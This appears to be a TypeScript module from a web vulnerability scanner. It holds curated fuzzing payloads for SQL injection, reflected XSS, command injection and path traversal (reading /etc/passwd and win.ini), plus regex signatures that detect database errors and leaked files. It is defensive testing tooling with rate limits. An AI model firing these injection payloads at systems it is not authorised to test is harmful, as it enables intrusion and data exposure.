export type FuzzVulnClass = "sql-injection" | "xss" | "command-injection" | "path-traversal";
export type FuzzTechnique = "error-based" | "time-based" | "reflected";

export interface FuzzPayload {
  value: string;
  vulnClass: FuzzVulnClass;
  technique: FuzzTechnique;
}

// Conservative, curated set (per user's explicit choice) - a handful of
// high-signal payloads per class rather than an exhaustive wordlist. Keeps
// request volume against the target low while still covering the most
// common real-world injection patterns across MySQL/MSSQL/PostgreSQL.
export function buildSqlInjectionPayloads(): FuzzPayload[] {
  return [
    { value: "'", vulnClass: "sql-injection", technique: "error-based" },
    { value: "' OR '1'='1", vulnClass: "sql-injection", technique: "error-based" },
    { value: "' OR '1'='1'-- -", vulnClass: "sql-injection", technique: "error-based" },
    { value: "' AND SLEEP(5)-- -", vulnClass: "sql-injection", technique: "time-based" },
    { value: "'; WAITFOR DELAY '0:0:5'--", vulnClass: "sql-injection", technique: "time-based" },
    { value: "' OR pg_sleep(5)-- -", vulnClass: "sql-injection", technique: "time-based" },
  ];
}

// Each payload embeds a per-scan random marker (rather than a fixed string)
// so a hit can only mean "our payload was reflected," never "the page
// happened to already contain the word script."
export function buildXssPayloads(marker: string): FuzzPayload[] {
  return [
    { value: `<script>alert('${marker}')</script>`, vulnClass: "xss", technique: "reflected" },
    { value: `"><svg onload=alert('${marker}')>`, vulnClass: "xss", technique: "reflected" },
    { value: `'><img src=x onerror=alert('${marker}')>`, vulnClass: "xss", technique: "reflected" },
  ];
}

// Each shell metacharacter style (;, |, backticks, $()) covers a different
// injection context (direct concatenation into a shell command vs. into a
// subshell). Embeds the same per-scan marker convention as XSS - a hit means
// the marker text appeared in the response.
export function buildCommandInjectionPayloads(marker: string): FuzzPayload[] {
  return [
    { value: `; echo ${marker}`, vulnClass: "command-injection", technique: "reflected" },
    { value: `| echo ${marker}`, vulnClass: "command-injection", technique: "reflected" },
    { value: `\`echo ${marker}\``, vulnClass: "command-injection", technique: "reflected" },
    { value: `$(echo ${marker})`, vulnClass: "command-injection", technique: "reflected" },
  ];
}

// Covers both Unix (/etc/passwd) and Windows (win.ini) targets with enough
// ../ segments to escape typical web-root nesting depths.
export function buildPathTraversalPayloads(): FuzzPayload[] {
  return [
    { value: "../../../../../../etc/passwd", vulnClass: "path-traversal", technique: "reflected" },
    { value: "..\\..\\..\\..\\..\\..\\windows\\win.ini", vulnClass: "path-traversal", technique: "reflected" },
    { value: "....//....//....//....//....//....//etc/passwd", vulnClass: "path-traversal", technique: "reflected" },
  ];
}

/** File-content signatures for the two path-traversal targets above - matching one means the actual file was read, not just an error message. */
export const PATH_TRAVERSAL_SIGNATURES: RegExp[] = [/root:.*:0:0:/, /\[fonts\]/i, /\[extensions\]/i];

// Common DB error signatures, including .NET's SqlException since it's a
// frequent real-world hit for IIS/ASP.NET-hosted apps.
export const SQL_ERROR_SIGNATURES: RegExp[] = [
  /you have an error in your sql syntax/i,
  /warning:\s*mysql/i,
  /unclosed quotation mark after the character string/i,
  /microsoft ole db provider for sql server/i,
  /microsoft odbc/i,
  /system\.data\.sqlclient\.sqlexception/i,
  /npgsql\./i,
  /postgresql query failed/i,
  /sqlite3?::/i,
  /sqlite_exception/i,
  /ora-\d{5}/i,
  /quoted string not properly terminated/i,
];

export const TIME_BASED_DELAY_SECONDS = 5;
// Require most of the injected delay to actually show up before calling it a
// hit - guards against ordinary network/server jitter being mistaken for a
// successful time-based injection.
export const TIME_BASED_THRESHOLD_MS = 4000;

// Conservative cap on distinct parameters fuzzed per scan - keeps a fuzz
// pass bounded and considerate of the target regardless of site size.
export const MAX_FUZZ_TARGETS = 60;
// Minimum gap between requests - simple, deliberate rate limiting.
export const REQUEST_DELAY_MS = 200;
